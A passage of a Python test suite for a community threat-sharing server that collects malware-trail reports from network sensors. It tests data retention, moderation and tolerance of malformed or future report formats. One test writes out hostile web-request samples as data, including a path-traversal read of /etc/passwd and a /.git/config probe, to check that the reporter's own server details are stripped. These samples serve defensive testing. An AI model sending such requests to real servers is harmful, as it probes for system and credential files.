        self.assertNotEqual(self.store.db.execute("SELECT MIN(day) FROM hits").fetchone(), (server._day(59),))
        server.MAX_SIZE = 1000
        self.store.trim()
        self.assertTrue(self.store.full)
        self.assertEqual((self.post(self.network(3), address="5.5.3.1")[0], self.post(self.network(1), address="5.5.1.1")[0]), (503, 200))

    def test_leaving_removes_what_it_reported_at_once(self):
        self.trusted(1)
        self.assertEqual([_["inside"] for _ in self.counted()], [1])
        self.assertEqual(self.post({"kind": "look", "trail": "evil.example"}, address="5.5.1.1", path="/v1/tell")[0], 200)
        self.assertEqual([_["trail"] for _ in self.rows("told")], ["evil.example"])
        self.assertEqual(self.post({"id": "%032x" % 1}, address="5.5.1.1", path="/v1/leave")[0], 200)
        self.assertEqual(self.rows("told"), [])
        self.store.refresh()            # the counts follow within minutes
        self.assertEqual(self.counted(), [])
        overview = self.page("/api/overview")[1]
        self.assertEqual((overview["networks"], overview["trails"], overview["told"]), (0, 0, 0))

    def test_leaving_keeps_the_reports_by_hand_of_a_neighbour(self):
        self.trusted(1)
        self.assertEqual(self.post(self.network(2), address="5.5.1.2")[0], 200)
        self.assertEqual(self.post({"kind": "look", "trail": "evil.example"}, address="5.5.1.2", path="/v1/tell")[0], 200)
        self.assertEqual(self.post({"id": "%032x" % 1}, address="5.5.1.1", path="/v1/leave")[0], 200)
        self.assertEqual(len(self.rows("told")), 1)
        self.assertEqual(self.post({"id": "%032x" % 2}, address="5.5.1.2", path="/v1/leave")[0], 200)
        self.assertEqual(self.rows("told"), [])

    def test_trim_frees_old_totals_when_only_recent_hits_remain(self):
        self.addCleanup(setattr, server, "MAX_SIZE", server.MAX_SIZE)
        self.trusted(1)
        with self.store.lock, self.store.db:
            self.store.db.executemany("INSERT OR REPLACE INTO totals VALUES (?, ?, ?, ?)",
                                      [(server._day(back), trail, 1, 1) for back in range(2, 70) for trail in range(1, 20)])
        server.MAX_SIZE = self.store.size() * 9 // 10
        self.assertTrue(self.store._used() >= 0.9)
        self.store.trim()
        self.assertLess(self.store.size(), server.MAX_SIZE * 0.9)
        self.assertFalse(self.store.full)

    def test_ignored(self):
        for number in (1, 2, 3):
            self.trusted(number)
        ids = dict((_["name"], _["id"]) for _ in self.rows("networks"))
        first = [value for name, value in ids.items() if server.hashlib.sha256(b"%032x" % 1).hexdigest().startswith(name)][0]
        self.assertEqual(self.page("/api/ignore", {"network": first, "ignored": True, "note": "liar"})[0], 200)
        self.assertEqual([_["inside"] for _ in self.counted()], [2])
        self.assertEqual(self.post(self.network(1), address="5.5.1.1")[0], 200)                 # it is not told
        self.post({"id": "%032x" % 1}, address="5.5.1.1", path="/v1/leave")                     # and leaving does not wash it clean
        self.store.refresh()
        self.assertEqual([_["inside"] for _ in self.counted()], [2])
        self.assertEqual([_["note"] for _ in self.rows("networks") if _["ignored"]], ["liar"])
        self.page("/api/ignore", {"network": first, "ignored": True, "note": "liar", "place": True})
        self.post(self.network(77), address="5.5.1.200")                                        # a new id from there
        self.post(self.network(78), address="5.5.9.200")
        self.grow_old()
        self.assertEqual([_["inside"] for _ in self.counted()], [3])
        self.page("/api/ignore", {"network": first, "ignored": False})
        self.assertEqual([_ for _ in self.rows("networks") if _["ignored"]], [])
        second = [_["id"] for _ in self.rows("networks") if _["id"] != first and _["neighbours"] == 1][0]
        for ignored, inside in ((True, 2), (False, 3)):                                         # a wrong click costs nothing
            self.page("/api/ignore", {"network": second, "ignored": ignored})
            self.assertEqual([_["inside"] for _ in self.counted()], [inside])

    def test_two_counts_at_once(self):
        """A click on the page counts everything anew, also while the server does so by itself."""

        self.trusted(1, *[self.entry("n%d.example" % _, list="openphish.com") for _ in range(300)])
        problems = []

        def count():
            try:
                for _ in range(15):
                    self.store.refresh()
            except Exception as ex:
                problems.append(ex)
        threads = [threading.Thread(target=count) for _ in range(4)]
        for _ in threads:
            _.start()
        for _ in threads:
            _.join()
        self.assertEqual((problems, self.page("/api/overview")[1]["trails"]), ([], 300))

    def test_held(self):
        """A network that mostly sends names nobody has listed waits for a person."""

        rubbish = [self.entry("x%d.example" % _) for _ in range(30)]
        self.trusted(1)
        for number in (2, 3):
            self.trusted(number, self.entry(false_alarm=True), *rubbish)
        self.assertEqual([(_["inside"], _["marked"]) for _ in self.counted()], [(1, 0)])
        self.trusted(2)                                                                         # one good report does not help
        self.assertEqual([_["inside"] for _ in self.counted()], [1])
        overview = self.page("/api/overview")[1]
        self.assertEqual((overview["held"], overview["active"]), (2, 1))
        held = [_ for _ in self.rows("networks") if _["held"] == server.HELD]
        self.assertEqual(self.rows("networks")[-2:], held)                                      # after those who help
        code, answer = self.page("/api/network?id=%d" % held[0]["id"])
        self.assertEqual((code, answer["sent"]), (200, [{"day": DATE, "trails": 1, "inside": 1, "events": 5}]))
        self.assertEqual([(_["trail"], _["why"]) for _ in self.rows("sent", "&id=%d" % held[0]["id"])], [("evil.example", ["x", "y"])])
        self.assertNotIn("place", answer)
        self.assertEqual((self.page("/api/network?id=99")[0], self.page("/api/network?id=x")[0]), (404, 400))
        for ignored in (True, False):                                                           # as it was before: still held
            self.page("/api/ignore", {"network": held[0]["id"], "ignored": ignored, "place": ignored})
        self.assertEqual(self.page("/api/overview")[1]["held"], 2)
        self.page("/api/ignore", {"network": held[0]["id"], "ignored": False})
        self.trusted(2, self.entry(), *rubbish)                                                 # looked at is looked at
        self.trusted(3, self.entry(), *rubbish)
        self.assertEqual([_["inside"] for _ in self.counted()], [2])
        self.assertIn("looked at, it is trusted, by me", self.rows("journal")[0]["what"])
        self.page("/api/ignore", {"network": held[0]["id"], "ignored": False, "hold": True})
        self.assertEqual([_["inside"] for _ in self.counted()], [1])                          # and back

    # What versions out there send, word by word. Never change or remove one of these: those servers are not updated because we would like it.
    SENT = {
        "4.0-rc5": {"version": "4.0", "date": DATE, "setup": {"os": "debian 13", "arch": "aarch64", "python": "3.13", "container": False, "machine": "Raspberry Pi 3", "cores": 4, "memory": 1, "sensors": 1, "remote_sensors": 0, "packets": 95, "lost": 0.0, "alerts": ["email"]},
                    "trails": [{"trail": "evil.example", "type": "DNS", "list": "static", "events": 5, "devices": 2, "inbound": False, "connected": None, "false_alarm": False},
                               {"trail": "9.8.7.6", "type": "IP", "list": "static", "events": 1, "devices": 1, "inbound": True, "connected": False, "false_alarm": False}]},
        # made up: more is said, in new words, and some of the old is gone
        "a later one": {"format": 3, "version": "5.2.1-dev+git20290101", "date": DATE, "setup": {"os": {"name": "debian", "version": 17}, "arch": "riscv64", "cores": 512, "gpu": [1, 2], "alerts": ["matrix"]}, "clusters": [{"a": [1]}],
                        "trails": [{"trail": "evil.example", "type": "JA4-hash", "list": ["static", "other"], "events": 5, "inbound": False, "first": "12:00", "score": {"x": 1}}, {"trail": "9.8.7.6", "inbound": True},
                                   {"trail": {"name": "other.example"}, "inbound": False}, {"pattern": "new kind"}]},
    }

    # ---- reports by hand ----

    EVENT = {"trail": "(cdn).evil.example (NXDOMAIN)", "info": "some malware", "reference": "(static)", "type": "DNS", "src_ip": "192.168.77.1", "dst_ip": "10.0.0.53"}

    def test_a_report_by_hand(self):
        config.ENABLE_COMMUNITY = False                     # it needs no membership
        content = community.tip("false", self.EVENT, "our  printer\n", 7, 2)
        self.assertEqual(content, {"kind": "false", "trail": "evil.example", "name": "cdn.evil.example", "type": "DNS", "list": "static", "info": "some malware", "events": 7, "devices": 2, "note": "our printer", "version": content["version"]})
        self.assertEqual(community.tell(content)["answer"], "open")
        self.assertEqual([(_["trail"], _["people"], _["wrong"], _["notes"], _["name"], _["why"]) for _ in self.rows("told")], [("evil.example", 1, 1, "our printer", "cdn.evil.example", ["x", "y"])])
        self.assertEqual((self.page("/api/overview")[1]["told"], self.store.db.execute("SELECT COUNT(*) FROM networks").fetchone()[0]), (1, 0))
        community.follow()
        self.assertEqual(community.told(self.EVENT)["answer"], "open")
        self.page("/api/decide", {"trail": "evil.example", "kind": "real", "reason": "it is what it is"})
        community.follow()
        self.assertEqual((community.told(self.EVENT)["answer"], community.told(self.EVENT)["reason"]), ("real", "it is what it is"))
        self.assertEqual(self.rows("told"), [])
        self.assertIsNone(community.told(dict(self.EVENT, trail="other.example")))
        self.assertFalse(os.path.exists(community._path()))         # nobody joined by this

    def test_somebody_waits(self):
        sent, url = [], "http://ntfy.example/x"
        with mock.patch.object(server.urllib.request, "urlopen", lambda request, timeout: sent.append(request.data) or mock.MagicMock()):
            last = server.notify(self.store, None, url)
            self.assertEqual((sent, last[1]), ([], 0))
            self.store.tell(b"12345678", b'{"kind": "look", "trail": "a.example"}')
            self.assertEqual(server.notify(self.store, last, url), last)            # not twice within an hour
            last = server.notify(self.store, (0, 0), url)
            self.assertEqual((sent, last[1]), ([b"1 report by hand waits for an answer"], 1))
            self.assertEqual(server.notify(self.store, (0, 1), url), (0, 1))        # nor again about the same one
            self.store.decide("a.example", "fine")
            self.assertEqual(server.notify(self.store, (0, 1), url), (0, 0))        # the next one counts again
            self.assertIsNone(server.notify(self.store, None, None))
        self.assertEqual(len(sent), 1)

    def test_a_report_about_what_is_gone_already(self):
        self.assertEqual(community.tell(community.tip("false", dict(self.EVENT, trail="was.example")))["answer"], "gone")
        self.assertEqual(self.rows("told"), [])

    def test_a_report_about_what_nobody_lists(self):
        found = community.tip("look", dict(self.EVENT, trail="(btmaq).com", reference="(heuristic)"))
        self.assertEqual((found["trail"], found["list"]), ("btmaq.com", "heuristic"))
        community.tell(found)
        self.assertEqual(community.about("evil.example")["reference"], "(static)")
        community.tell(community.tip("look", community.about("new.example")))
        self.assertEqual({(_["trail"], _["list"]) for _ in self.rows("told")}, {("btmaq.com", "heuristic"), ("new.example", "")})
        self.page("/api/decide", {"trail": "new.example", "kind": "add"})
        community.follow()
        self.assertEqual(community.told({"trail": "new.example"})["answer"], "add")

    def test_what_is_not_reported_by_hand(self):
        for change in ({"reference": "(custom)"}, {"reference": "my-feed.example"}, {"reference": "(heuristic)", "trail": "nas.lan"}, {"reference": "(heuristic)", "trail": "192.168.77.5", "type": "DNS", "dst_ip": "9.9.9.9"}, {"trail": detection.NAME}):
            self.assertRaises(ValueError, community.tip, "false", dict(self.EVENT, **change))
        # an attack on the user's own web server: who it came from, never whose server it was
        for change in ({"trail": "www.mine.example.org(/x.php?a=../../etc/passwd) (HTTP 404)", "reference": "(heuristic)", "type": "URL"}, {"trail": "188.1.2.3(/.git/config)", "reference": "(heuristic)", "type": "URL"},
                       {"trail": "(www.mine.example.org)/evil.php (HTTP 301)", "type": "URL"}, {"trail": "(mine).evil.example (HTTP 200)", "type": "DNS"}):
            content = community.tip("look", dict(self.EVENT, src_ip="5.6.7.8", dst_ip="192.168.77.3", **change))
            self.assertNotRegex(json.dumps(content), r"mine|188\.1|192\.168")
        content = community.tip("look", dict(self.EVENT, trail="(c2VjcmV0).tunnel.example (NXDOMAIN)", info="potential dns tunneling (suspicious)", reference="(heuristic)"))
        self.assertEqual((content["trail"], content["name"]), ("tunnel.example", ""))
        for name in ("nas.local", "192.168.0.1", "own.example"):
            self.assertRaises(ValueError, community.tip, "look", community.about(name))
        self.assertRaises(ValueError, community.tip, "false", community.about("new.example"))
        self.assertRaises(ValueError, community.tip, "x", self.EVENT)

    def test_hostile_reports_by_hand(self):
        good = {"kind": "look", "trail": "new.example"}
        self.assertEqual(self.post(good, path="/v1/tell", address="5.5.1.1")[0], 200)
        for number, change in enumerate(({"trail": 5}, {"trail": "nas.lan"}, {"trail": "192.168.0.1"}, {"kind": "false"}, {"trail": "x" * 600}, {"trail": "a\nb"})):
            self.assertEqual(self.post(dict(good, **change), path="/v1/tell", address="5.5.2.1")[0], 400, change)
        for content in (b"", b"[]", b"null", b"[" * 5000):
            self.assertEqual(self.post(content, path="/v1/tell", address="5.5.3.1")[0], 400)
            self.assertEqual(self.post(content, path="/v1/told", address="5.5.3.1")[0], 400)
        self.post(dict(good, note="<b>\x00\u202e" + "n" * 9000, info="<i>", name={"a": 1}, list=["x"], version=5), path="/v1/tell", address="5.5.1.1")
        row, = self.rows("told")                             # the same again replaces it
        self.assertEqual((len(row["notes"]) <= server.MAX_NOTE, "\x00" in row["notes"], "\u202e" in row["notes"], row["info"], row["people"]), (True, False, False, "i", 1))
        codes = [self.post(dict(good, trail="n%d.example" % _), path="/v1/tell", address="5.5.4.1")[0] for _ in range(server.MAX_TOLD_PLACE + 1)]
        self.assertEqual((codes[-2], codes[-1]), (200, 429))
        self.assertEqual({_["name"] for _ in self.rows("networks")}, set())

    def test_a_report_the_other_end_does_not_take(self):
        config.COMMUNITY_URL = self.public + "/older"
        with self.assertRaisesRegex(ValueError, "does not take reports by hand"):
            community.tell(community.tip("false", self.EVENT))
        config.COMMUNITY_URL = "http://127.0.0.1:9"
        self.assertRaises(ValueError, community.tell, community.tip("false", self.EVENT))
        self.assertIsNone(community.told(self.EVENT))

    # Half a list arrives: every real malware trail that is missing would be silenced for everybody
    def test_many_trails_gone_at_once(self):
        names = ["m%d.example" % _ for _ in range(100)]
        self.store.published.load(["%s,x,(static)" % _ for _ in names])
        self.trusted(1, *[self.entry(_) for _ in names])
        self.store.published.load(["%s,x,(static)" % _ for _ in names[60:]])
        self.store.compare()
        self.assertEqual(json.loads(self.store.false_alarms[0].decode("ascii")), {"confirmed": {}, "false_alarms": {}})
        self.assertEqual(self.page("/api/overview")[1]["held_back"], 60)
        self.store.published.load(["%s,x,(static)" % _ for _ in names])
        self.store.compare()
        self.assertEqual(self.page("/api/overview")[1]["held_back"], 0)
        self.store.published.load(["%s,x,(static)" % _ for _ in names[5:]])         # what a correction looks like
        self.store.compare()
        self.assertEqual(set(json.loads(self.store.false_alarms[0].decode("ascii"))["false_alarms"]), set(names[:5]))
        with self.store.lock, self.store.db:
            self.store.db.execute("UPDATE trails SET gone = '2020-01-01' WHERE gone IS NOT NULL")
        self.store.compare()                                 # everybody has the new list by then
        self.assertEqual(json.loads(self.store.false_alarms[0].decode("ascii")), {"confirmed": {}, "false_alarms": {}})

    # reports by hand, as they were sent
    TOLD = {"kind": "look", "trail": "evil.example", "name": "cdn.evil.example", "type": "DNS", "list": "static", "info": "some malware", "events": 5, "devices": 1, "note": "a printer", "version": "4.0"}

    @staticmethod
    def mutated(value):
        """(what was done, the same with one thing changed) for every place in it, and everything a later version could put there"""

        def walk(part, path):
            for key in list(part) if isinstance(part, dict) else range(len(part)):
                yield part, key, path + (key,)
                if isinstance(part[key], (dict, list)):
                    for _ in walk(part[key], path + (key,)):
                        yield _

        text = json.dumps(value)
        for path in [_[2] for _ in walk(value, ())]:
            changes = [("is " + json.dumps(_)[:30], lambda part, key, new=_: part.__setitem__(key, new)) for _ in (None, "", "new words", "x" * 5000, "5", 0, -1, 1.5, 10 ** 30, float("nan"), True, False, [], {}, [[]], [{}], {"value": 5}, ["a", 1, None, {"b": []}])]
            changes += [("is gone", lambda part, key: part.pop(key)), ("is in a list", lambda part, key: part.__setitem__(key, [part[key]])), ("is in an object", lambda part, key: part.__setitem__(key, {"is": part[key], "since": 1}))]
            if isinstance(path[-1], str):
                changes += [("has another name", lambda part, key: part.__setitem__("new_" + key, part.pop(key))), ("has a neighbour", lambda part, key: part.update({"\u202e<b>'new": {"a": [part[key]]}}))]
            for what, change in changes:
                copy = part = json.loads(text)
                for step in path[:-1]:
                    part = part[step]
                change(part, path[-1])
                yield "%s %s" % (".".join(map(str, path)), what), copy
        for number in range(1, 40):         # and a good many of these at the same time
            copy = json.loads(text)
            for at in (3, 5, 7):
                part, key, _ = (lambda every: every[number * at % len(every)])(list(walk(copy, ())))
                part[key] = [None, {"x": 1}, "y", [2], -3][number * at % 5]
            yield "several, %d" % number, copy

    FULL = {"version": "4.0", "date": DATE, "setup": {"os": "debian 13", "cores": 4, "lost": 0.5, "container": False, "alerts": ["email"]},
            "trails": [{"trail": "evil.example", "type": "DNS", "list": "static", "events": 5, "devices": 2, "inbound": False, "connected": None, "false_alarm": False}, {"trail": "other.example", "type": "DNS", "list": "static", "events": 7, "devices": 3, "inbound": False, "connected": True, "false_alarm": True}],
            "finds": [{"how": "name", "what": "cdn.evil.example", "trail": "evil.example", "info": "some malware", "infected": 0, "events": 5, "devices": 1, "sources": 0, "beside": ["other.example"]}, {"how": "server", "what": "5.6.7.8:80", "trail": "", "info": "", "infected": 0, "events": 1, "devices": 0, "sources": 1, "beside": []}]}

    def test_whatever_a_later_report_looks_like(self):
        """Every part of it gone, renamed, of another type or with something new next to it: it is taken, the rest of it counts, and what was not understood is kept"""

        count = 0
        views = ["/api/overview", "/api/findings", "/api/network?id=1", "/api/trail?id=1", "/api/sparks?ids=1,2"] + ["/api/rows?view=" + _ for _ in ("networks", "every", "threats", "maybe", "fresh", "inside", "sent&id=1")]
        for what, report in self.mutated(self.FULL):
            if report.get("date") != DATE:
                self.assertRaises(server.Refused, self.store.take, b"12345678", json.dumps(dict(report, id="%032x" % 1)).encode("utf8"))
                continue
            count += 1
            self.store.counted.clear()
            self.assertEqual(set(self.store.take(b"12345678", json.dumps(dict(report, id="%032x" % 1)).encode("utf8"))), {"networks", "seen", "few", "helped"}, what)
            hits = dict((_[0], _[1:]) for _ in self.store.db.execute("SELECT t.trail, h.events, h.devices, h.inbound, h.connected, h.marked FROM hits h JOIN trails t ON t.id = h.trail"))
            before = report.get("trails") if isinstance(report.get("trails"), list) else []
            for good, expected in ((self.FULL["trails"][0], (5, 2, 0, None, 0)), (self.FULL["trails"][1], (7, 3, 0, 1, 1))):
                if good in before:          # untouched: it has to be there, whatever happened around it
                    self.assertEqual(hits.get(good["trail"]), expected, what)
            if not what.startswith("several"):
                self.assertTrue(len(hits) == 2 or what.startswith("trails"), what)
            strange, kept = self.store.db.execute("SELECT strange FROM networks").fetchone()[0], self.store.db.execute("SELECT report FROM later").fetchall()
            self.assertEqual((bool(strange), "<" in strange, "\u202e" in strange), (bool(kept), False, False), what)
            if "has " in what and not what.startswith("trails.0 "):
                self.assertTrue(strange, what)
            if kept:
                again = json.loads(gzip.decompress(kept[0][0]).decode("utf8"))
                self.assertEqual(json.dumps(again, sort_keys=True), json.dumps(dict(report, id=None), sort_keys=True), what)          # all of it, but whose it is
            if count % 25 == 0 or what.startswith(("setup", "trails.0.inbound")) and count % 3 == 0:
                self.grow_old()
                for path in views:
                    code, answer = self.page(path)
                    self.assertTrue(code == 200 or path.startswith("/api/rows") and code == 400 and "sent" in path, (what, path, answer))
        self.assertGreater(count, 900)

    def test_what_was_not_understood_is_read_later(self):
        """An update of the server teaches it a new word. What had it before is not lost"""

        report = json.loads(json.dumps(self.FULL))
        report["trails"][0]["hits"] = {"total": report["trails"][0].pop("events")}
        report["finds"].append({"how": "fingerprint", "what": "t13d1516h2", "events": 3})
        self.assertEqual(self.post(dict(report, id="%032x" % 1), address="5.6.7.1")[0], 200)
        events = "SELECT h.events FROM hits h JOIN trails t ON t.id = h.trail WHERE t.trail = 'evil.example'"
        self.assertEqual(self.store.db.execute(events).fetchone(), (1,))           # for now it claims nothing
        self.grow_old()
        self.assertEqual(self.page("/api/overview")[1]["strange"], [["finds.how.fingerprint, trails.hits", 1, "4.0"]])
        self.assertEqual(self.page("/api/network?id=1")[1]["strange"], "finds.how.fingerprint, trails.hits")
        self.assertEqual(self.store.read_again(), 0)                               # still the same server
        checked = server.checked

        def newer(content, kept=False):
            content = json.loads(content.decode("utf8"))
            for entry in content["trails"]:
                if "hits" in entry:
                    entry["events"] = entry.pop("hits")["total"]
            return checked(json.dumps(content).encode("utf8"), kept)
        with mock.patch.object(server, "READER", "a later one"), mock.patch.object(server, "checked", newer), mock.patch.dict(server.HOWS, fingerprint=r"\w+"), mock.patch.object(server, "is_public", lambda _: True):
            self.assertEqual(self.store.read_again(), 1)
        self.assertEqual(self.store.db.execute(events).fetchone(), (5,))
        self.assertEqual(self.store.db.execute("SELECT what, events FROM finds WHERE how = 'fingerprint'").fetchall(), [("t13d1516h2", 3)])
        self.assertEqual((self.store.db.execute("SELECT strange, days FROM networks").fetchall(), self.store.db.execute("SELECT COUNT(*) FROM later").fetchone()), ([("", 3)], (0,)))

    def test_what_is_kept_has_an_end(self):
        report = dict(self.FULL, more="".join(chr(65 + _ % 57) for _ in os.urandom(3000)))
        with mock.patch.object(server, "MAX_LATER", 12000):
            for number in range(1, 9):
                self.assertEqual(self.post(dict(report, id="%032x" % number), address="5.6.%d.1" % number)[0], 200)
                if number == 1:
                    self.grow_old()
        size, = self.store.db.execute("SELECT SUM(LENGTH(report)) FROM later").fetchone()
        self.assertTrue(3000 < size <= 12000, size)
        self.assertIn((1,), self.store.db.execute("SELECT network FROM later").fetchall())      # who counts goes last
        self.assertEqual(self.store.db.execute("SELECT COUNT(*) FROM hits").fetchone(), (16,))
        self.store.leave(None, json.dumps({"id": "%032x" % 1}).encode("ascii"))
        self.assertNotIn((1,), self.store.db.execute("SELECT network FROM later").fetchall())
        with self.store.db:
            self.store.db.execute("UPDATE later SET day = ?", (server._day(server.KEEP_LATER + 1),))
        self.store.trim()
        self.assertEqual(self.store.db.execute("SELECT COUNT(*) FROM later").fetchone(), (0,))

    def test_whatever_a_later_report_by_hand_looks_like(self):
        for what, content in self.mutated(self.TOLD):
            self.store.counted.clear()
            if content.get("trail") != "evil.example" or content.get("kind") == "false":
                continue
            self.assertEqual(self.store.tell(b"12345678", json.dumps(content).encode("utf8"))["answer"], "open", what)
            row, = self.rows("told") if "note" in what or "several" in what else [None]
            if "neighbour" in what or "another name" in what:
                self.assertIn("not understood", self.store.db.execute("SELECT note FROM tips").fetchone()[0], what)
        self.store.tell(b"12345678", json.dumps(dict(self.TOLD, kind="add this", severity="high")).encode("utf8"))
        self.assertEqual(self.rows("told")[0]["notes"], "a printer [not understood: kind.add?this, severity]")
        self.store.decide("evil.example", "fine")
        for what, content in self.mutated({"trails": [{"trail": "evil.example", "list": "static"}, {"trail": "other.example", "list": "static"}]}):
            if isinstance(content.get("trails"), list) and {"trail": "evil.example", "list": "static"} in content["trails"]:
                self.assertEqual(self.store.told(None, json.dumps(content).encode("utf8"))["answers"].get("evil.example"), {"answer": "fine", "reason": ""}, what)

    def test_whatever_a_later_server_answers(self):
        """Most servers out there are never updated, and this one will be. It must not stop them, whatever it says one day"""

        said = {}
        self.addCleanup(setattr, community, "_ask", community._ask)
        community._ask = lambda path, content=None, headers=(): (json.dumps(said[path]), {"code": 200, "headers": {"etag": "x"}})
        good = {"networks": 9, "seen": {"evil.example": 5}, "few": ["9.8.7.6"], "helped": {"false": 2, "add": 1, "real": 0}}
        for what, answer in self.mutated(good):
            said["/v1/report"] = answer
            present = community.send(DATE)                  # it has arrived: never an error, never sent again
            self.assertEqual((present["date"], community.state()["date"]), (DATE, DATE), what)
            self.assertLessEqual(set(present["seen"]), {"evil.example", "9.8.7.6"}, what)
            if answer.get("seen") == good["seen"]:
                self.assertEqual(present["seen"]["evil.example"], 5, what)
            community.status()
            community.seen("evil.example")
            self._cli("community")
        for what, answer in self.mutated({"false_alarms": {"evil.example": "why", "other.example": "why not"}, "confirmed": {"bad.example": "real", "worse.example": ""}}):
            said["/v1/false-alarms"] = answer
            community.fetch_false_alarms()
            self.assertEqual(community.state()["date"], DATE)           # nothing of its own is lost
            self.assertIsNone(community.confirmed("innocent.example", "(static)"), what)
            self.assertFalse(community.is_false_alarm("innocent.example", "(static)"), what)
            if isinstance(answer.get("false_alarms"), dict) and answer["false_alarms"].get("evil.example") == "why":
                self.assertTrue(community.is_false_alarm("evil.example", "(static)"), what)
        for what, answer in self.mutated({"answer": "open", "reason": ""}):
            said["/v1/tell"] = answer
            community.tell(dict(self.TOLD, trail="evil.example"))
            self._cli("report")
            with mock.patch.object(community, "MAX_TOLD_DAY", 10 ** 6):
                for second, after in list(self.mutated({"answers": {"evil.example": {"answer": "fine", "reason": "ours"}, "x.example": {"answer": "real"}}}))[::7]:
                    said["/v1/told"] = after
                    community.follow()
                    self.assertEqual(set(community._told()), {"evil.example"}, second)
        # a word nobody knows here is shown, and asked about until there is a last one
        said["/v1/tell"], said["/v1/told"] = {"answer": "in work", "reason": "we asked them"}, {"answers": {"evil.example": {"answer": "fine", "reason": "ours"}}}
        community.tell(dict(self.TOLD))
        self.assertIn("in work (we asked them)", self._cli("report"))
        community.follow()
        self.assertEqual(community._told()["evil.example"]["answer"], "fine")

    def _cli(self, command):
        from core import cli
        with mock.patch("sys.stdout", io.StringIO()) as out, mock.patch.object(cli, "_configured", lambda: None):
            cli.COMMANDS[command]([])
        return out.getvalue()

    def test_whatever_a_later_version_left_in_the_files(self):
        """Going back to an older version, or a file that was damaged"""

        now = int(time.time())
        good = {"id": "ab" * 16, "date": DATE, "at": now, "networks": 9, "seen": {"evil.example": 5}, "false_alarms": {"other.example": "why"}, "confirmed": {"evil.example": "real"}, "helped": {"false": 2, "add": 1}, "tag": '"x"', "later": {"a": 1}}
        with mock.patch.object(community, "_ask", lambda *_, **__: ("{}", {"code": 200, "headers": {}})):
            for what, content in self.mutated(good):
                for name, content in ((community.STATE_FILE, content), (community.TOLD_FILE, content)):
                    with open(os.path.join(self.dir, name), "w") as f:
                        json.dump(content, f)
                community._failed.update(at=0, why=None)
                community._asked["at"] = community._followed["at"] = 0
                community.status()
                community.seen("evil.example")
                community.is_false_alarm("evil.example", "(static)")
                community.confirmed("evil.example", "(static)")
                community.told(dict(self.EVENT))
                community.step(now)
                self.assertEqual(community.status()["problem"], None, what)
                self._cli("community")
                self._cli("report")
            for what, entry in self.mutated({"answer": "open", "reason": "", "kind": "false", "list": "static", "at": now, "later": 1}):
                with open(os.path.join(self.dir, community.TOLD_FILE), "w") as f:
                    json.dump({"evil.example": entry, "x.example": {"answer": "fine", "reason": "", "kind": "false", "list": "static", "at": now}}, f)
                community._followed["at"] = 0
                community.follow()
                community._keep_told(lambda present: None)
                self.assertIn("x.example", community._told(), what)
                self._cli("report")

    def test_every_version_is_understood(self):
        for number, (version, report) in enumerate(sorted(self.SENT.items())):
            code, answer = self.post(dict(report, id="%032x" % number), address="5.7.%d.1" % number)
            self.assertEqual((code, set(answer)), (200, {"networks", "seen", "few", "helped"}), version)     # 4.0-rc5 reads these two
        self.grow_old()
        self.assertEqual({_["trail"]: (_["inside"], _["outside"]) for _ in self.rows("every")}, {"evil.example": (2, 0), "9.8.7.6": (0, 2)})
        self.assertEqual({_["held"] for _ in self.rows("networks")}, {0})
        self.assertEqual(set(json.loads(self.ask(self.public + "/v1/false-alarms")[1])), {"false_alarms", "confirmed"})
        for path in ("/api/overview", "/api/trail?id=1", "/api/network?id=1", "/api/network?id=2"):
            self.assertEqual(self.page(path)[0], 200)

    def test_the_client_sends_what_was_promised(self):
        now, then = community.report(DATE), self.SENT["4.0-rc5"]
        self.assertLessEqual(set(then), set(now))                                           # more is fine, less is not
        self.assertLessEqual(set(then["setup"]), set(now["setup"]))
        for entry in now["trails"]:
            self.assertLessEqual(set(then["trails"][0]), set(entry))

    def test_a_newer_server(self):
        self.store.take = lambda *_: {"format": 7, "networks": 12, "seen": {"evil.example": 5, "other.example": {"count": 3}}, "news": ["x"]}
        report = community.report
        self.addCleanup(setattr, community, "report", report)
        community.report = lambda date: dict(self.SENT["4.0-rc5"], trails=[self.entry(), self.entry("other.example")])
        self.assertEqual({name: value for name, value in community.send(DATE).items() if name in ("networks", "seen")}, {"networks": 12, "seen": {"evil.example": 5}})
        self.store.take = lambda *_: {"members": 12}
        self.assertEqual(community.send(DATE)["networks"], 12)          # not said any more: the last one known
        self.store.take = lambda *_: {"networks": 12}
        self.assertEqual(community.send(DATE)["seen"], {})

    def test_a_database_of_a_later_version(self):
        self.trusted(1)
        with self.store.lock, self.store.db:
            for table in ("networks", "trails", "hits", "totals", "decisions", "journal"):
                self.store.db.execute("ALTER TABLE %s ADD COLUMN later TEXT DEFAULT 'x'" % table)
        store = server.Store(self.dir)
        store.published.load(["evil.example,x,y"])
        store.take(b"12345678", json.dumps(self.network(5)).encode("utf8"))
        store.decide("evil.example", "false", "why")
        store.trim()
        store.refresh()
        self.assertEqual([_["trail"] for _ in store.rows("false")["rows"]], ["evil.example"])

    def test_a_missing_published_list_does_not_stop_the_page_counting(self):
        for name, published in (("missing", None), ("damaged", b"0" * 64 + b"\n" + b"x" * 80)):
            folder = os.path.join(self.dir, name)
            os.mkdir(folder)
            db = sqlite3.connect(os.path.join(folder, "community.sqlite"))
            db.executescript(server.SCHEMA % (server.FOUND, server.SUMMARY, server.SEEN, server.SEEN))
            db.execute("INSERT INTO trails (trail, type, list, first) VALUES ('evil.example','DNS','static',?)", (DATE,))
            db.commit()
            db.close()
            if published is not None:
                with open(os.path.join(folder, "published.bin"), "wb") as f:
                    f.write(published)
            store = server.Store(folder)
            store.refresh()
            self.assertEqual((store.ready, store.published.hashes), (True, None), name)
            self.assertEqual(store.rows("every")["rows"], [], name)

    def test_a_database_of_rc5(self):
        folder = os.path.join(self.dir, "old")
        os.mkdir(folder)
        old = sqlite3.connect(os.path.join(folder, "community.sqlite"))
        old.executescript((server.SCHEMA % (server.FOUND, server.SUMMARY, server.SEEN, server.SEEN)).replace(", held INTEGER DEFAULT 0", "").replace(", sort INTEGER", ""))
        old.execute("INSERT INTO networks (hash, first, last, days, trails, unknown) VALUES ('abc', ?, ?, 3, 1, 0)", (DATE, DATE))
        old.commit()
        old.close()
        with open(os.path.join(folder, "published.bin"), "wb") as f:
            f.write(b"0" * 64 + b"\n" + b"x" * 80)
        store = server.Store(folder)
        self.assertEqual((store.published.hashes, store.published.why("evil.example")), (None, None))
        store.refresh()
        self.assertEqual((store.rows("inside")["rows"], [_["held"] for _ in store.rows("networks")["rows"]]), ([], [0]))

    def test_hostile_reports(self):
        entry = self.entry()
